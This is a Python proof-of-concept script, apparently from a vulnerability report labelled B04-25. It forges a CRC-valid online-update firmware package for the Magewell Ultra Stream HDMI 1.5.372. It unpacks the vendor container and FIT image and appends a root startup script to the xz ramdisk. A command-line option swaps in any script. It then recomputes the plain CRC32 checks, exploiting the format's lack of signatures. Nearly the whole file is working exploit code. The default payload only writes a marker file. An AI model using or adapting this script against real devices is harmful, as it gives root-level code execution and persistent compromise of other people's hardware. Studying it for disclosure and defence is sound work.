#!/usr/bin/env python3
"""Craft an attacker-controlled, CRC-valid .mwf package for Magewell Ultra Stream HDMI 1.5.372.

Container (verified on ultra_stream_hdmi_rev_e_1_5_372.mwf):
  0x000  "MRFS", u32 unknown (build tag), u32 version=2, u32 count=5, 24 bytes unused
  0x030  count * 64-byte entries: char name[32], u32 offset, u32 size, u32 crc32, u32 expanded
         (crc32 is zlib.crc32 over the stored bytes; expanded != 0 means the entry is zlib data)
  data   entries back to back: layout.ini, mode1.ini, mode2.ini, uboot, itb.normal
  itb.normal = U-Boot FIT (flattened device tree) with kernel@1 and ramdisk@1 (xz -> newc cpio),
         no hash / signature / key node anywhere.

What this script changes in the vendor package:
  1. appends one more newc archive to the ramdisk (adds etc/rcS.d/S99zzpoc, a start-up script);
  2. optionally rewrites ProductID in layout.ini (--product-id), only needed to match the
     flash-less emulated device whose own ProductID reads as 0.
Everything else is the vendor's bytes. The only values that have to be fixed are the plain CRC32s
of the changed MRFS entries - there is no signature, MAC or keyed hash anywhere in the format
(libmw_firmware: mw_crc32 only; sbox: popen("md5sum <file>") compared with the manifest's MD5).

Usage: craft_package.py <vendor.mwf> <out.mwf> [--product-id 0x0] [--script-text FILE]
"""
import argparse
import hashlib
import lzma
import struct
import sys
import zlib
from pathlib import Path

POC_SCRIPT = b"""#!/bin/sh
# B04-25 PoC marker - this file is not part of the vendor firmware 1.5.372.
echo "B04-25 PoC: code from the attacker-controlled online update package ran as root" > /etc/b04-25-poc
echo "=== B04-25 POC: /etc/rcS.d/S99zzpoc from the forged online-update package executed ==="
"""

ap = argparse.ArgumentParser()
ap.add_argument("vendor")
ap.add_argument("out")
ap.add_argument("--product-id", default=None, help="e.g. 0x0 (patch layout.ini [Header] ProductID)")
ap.add_argument("--script", default=None, help="file with the start-up script to add (default: marker script)")
ap.add_argument("--name", default="etc/rcS.d/S99zzpoc")
ap.add_argument("--no-append", action="store_true", help="only re-lay out the container (control sample)")
a = ap.parse_args()


def sha(b):
    return hashlib.sha256(b).hexdigest()


def newc(path, data, mode=0o100755, ino=1):
    name = path.encode() + b"\0"
    f = [ino, mode, 0, 0, 1, 0, 0, 0, 0, 0, 0, len(name), 0]
    d = b"070701" + b"".join(b"%08x" % x for x in f) + name
    d += b"\0" * (-len(d) % 4) + data
    d += b"\0" * (-len(d) % 4)
    return d


def trailer():
    return newc("TRAILER!!!", b"", 0, 2)


def dtb_parse(d):
    (magic, total, off_struct, off_strings, off_rsv, ver, last, cpu, size_strings, size_struct) = \
        struct.unpack_from(">10I", d)
    assert magic == 0xD00DFEED and total <= len(d)
    p = off_struct
    toks = []
    while True:
        tag, = struct.unpack_from(">I", d, p)
        p += 4
        if tag == 1:
            end = d.index(0, p)
            toks.append((1, d[p:end]))
            p = (end + 4) & ~3
        elif tag == 3:
            n, noff = struct.unpack_from(">II", d, p)
            p += 8
            toks.append((3, noff, d[p:p + n]))
            p = (p + n + 3) & ~3
        elif tag in (2, 4, 9):
            toks.append((tag,))
            if tag == 9:
                break
        else:
            raise SystemExit("bad FDT tag %d at %#x" % (tag, p - 4))
    return toks, d[off_strings:off_strings + size_strings], d[off_rsv:off_struct], ver, last, cpu


def dtb_build(toks, strings, rsv, ver, last, cpu):
    body = bytearray()
    for t in toks:
        if t[0] == 1:
            body += struct.pack(">I", 1) + t[1] + b"\0"
            body += b"\0" * (-len(body) % 4)
        elif t[0] == 3:
            body += struct.pack(">III", 3, len(t[2]), t[1]) + t[2]
            body += b"\0" * (-len(body) % 4)
        else:
            body += struct.pack(">I", t[0])
    off_rsv, off_struct, off_strings = 40, 40 + len(rsv), 40 + len(rsv) + len(body)
    total = off_strings + len(strings)
    total += -total % 4
    hdr = struct.pack(">10I", 0xD00DFEED, total, off_struct, off_strings, off_rsv, ver, last, cpu,
                      len(strings), len(body))
    out = hdr + rsv + bytes(body) + strings
    out += b"\0" * (total - len(out))
    return bytes(out)


src = Path(a.vendor).read_bytes()
assert src[:4] == b"MRFS"
version, count = struct.unpack_from("<II", src, 8)
assert (version, count) == (2, 5), (version, count)
entries = []
for j in range(count):
    nm, off, n, crc, exp = struct.unpack_from("<32sIIII", src, 48 + 64 * j)
    entries.append([nm.rstrip(b"\0").decode(), src[off:off + n], crc, exp])
    assert zlib.crc32(entries[-1][1]) == crc, entries[-1][0]

layout = zlib.decompress(entries[0][1])
print("vendor: layout.ini %d B, itb.normal %d B sha256 %s" % (len(layout), len(entries[4][1]), sha(entries[4][1])))

# 1) optional ProductID patch in layout.ini [Header]
if a.product_id:
    old = b"ProductID=0x301"
    assert layout.count(old) == 1
    layout = layout.replace(old, b"ProductID=" + a.product_id.encode())
    entries[0][1] = zlib.compress(layout, 9)
    entries[0][2] = zlib.crc32(entries[0][1])
    entries[0][3] = len(layout)
    print("layout.ini: ProductID=0x301 -> %s" % a.product_id)

# 2) append an archive with the PoC start-up script to the ramdisk
itb = entries[4][1]
toks, strings, rsv, ver, last, cpu = dtb_parse(itb)
script = Path(a.script).read_bytes() if a.script else POC_SCRIPT
extra = newc(a.name, script) + trailer()
extra += b"\0" * (-len(extra) % 512)
hit = 1 if a.no_append else 0
for t in ([] if a.no_append else toks):
    if t[0] == 3:
        prop = strings[t[1]:strings.index(0, t[1])]
        if prop == b"data":
            # the node stack is not tracked here; ramdisk is the data blob that is an xz stream
            if t[2][:6] == b"\xfd7zXZ\x00":
                cpio = lzma.decompress(t[2])
                new_cpio = cpio + extra
                new_xz = lzma.compress(new_cpio, format=lzma.FORMAT_XZ, check=lzma.CHECK_CRC32, preset=6)
                assert lzma.decompress(new_xz) == new_cpio
                print("ramdisk: cpio %d -> %d bytes, xz %d -> %d bytes" % (len(cpio), len(new_cpio), len(t[2]), len(new_xz)))
                idx = toks.index(t)
                toks[idx] = (3, t[1], new_xz)
                hit += 1
assert hit == 1, hit
new_itb = dtb_build(toks, strings, rsv, ver, last, cpu)
# self-check: the rebuilt FIT must parse again and contain the same non-data properties
t2, s2, r2, v2, l2, c2 = dtb_parse(new_itb)
sig = lambda ts: [(x[0], x[1], len(x[2])) if x[0] == 3 else x for x in ts]
assert sig(t2) == sig(toks)  # same nodes / properties / lengths after the rebuild
assert s2 == strings and r2 == rsv and (v2, l2, c2) == (ver, last, cpu)
entries[4][1] = new_itb
entries[4][2] = zlib.crc32(new_itb)

# 3) write the container back: same 0x170-byte header + entry table; entries keep their original
#    offsets unless an earlier entry changed its size (then everything after it is shifted).
head = bytearray(src[:0x170])
assert zlib.crc32(src[8:0x170]) == struct.unpack_from("<I", src, 4)[0], "header CRC rule changed"
orig_off = [struct.unpack_from("<I", src, 48 + 64 * j + 32)[0] for j in range(count)]
out_buf = bytearray(src)
shift = 0
for j, e in enumerate(entries):
    name, blob, crc, exp = e
    off = orig_off[j] + shift
    old_n = struct.unpack_from("<I", src, 48 + 64 * j + 36)[0]
    end_old = orig_off[j] + old_n
    assert len(out_buf) >= orig_off[j]
    out_buf[orig_off[j]:end_old] = blob          # replace in place (shorter/longer is fine)
    struct.pack_into("<IIII", head, 48 + 64 * j + 32, off, len(blob), zlib.crc32(blob), exp)
    shift += len(blob) - old_n
    if j == count - 1:
        del out_buf[off + len(blob):]            # last entry: drop trailing padding of the old file
out_buf[:0x170] = head
# the header field at +4 is zlib.crc32 over [+8, 0x170) (version, count, entry table) - a plain CRC,
# verified on the three vendor packages; recompute it for the changed table.
struct.pack_into("<I", out_buf, 4, zlib.crc32(bytes(out_buf[8:0x170])))
out = bytes(out_buf)
Path(a.out).write_bytes(out)

# final verification of the written file
chk = Path(a.out).read_bytes()
assert chk[:4] == b"MRFS" and struct.unpack_from("<II", chk, 8) == (2, 5)
assert zlib.crc32(chk[8:0x170]) == struct.unpack_from("<I", chk, 4)[0]
print("  header crc32 = %08x" % struct.unpack_from("<I", chk, 4)[0])
for j in range(5):
    nm, o, n, crc, exp = struct.unpack_from("<32sIIII", chk, 48 + 64 * j)
    assert zlib.crc32(chk[o:o + n]) == crc
    print("  %-12s off=0x%08x size=%-9d crc32=%08x expanded=%d" % (nm.rstrip(b"\0").decode(), o, n, crc, exp))
print("forged package: %s %d bytes sha256 %s md5 %s" % (a.out, len(chk), sha(chk), hashlib.md5(chk).hexdigest()))
print("vendor package sha256 %s (%d bytes)" % (sha(src), len(src)))
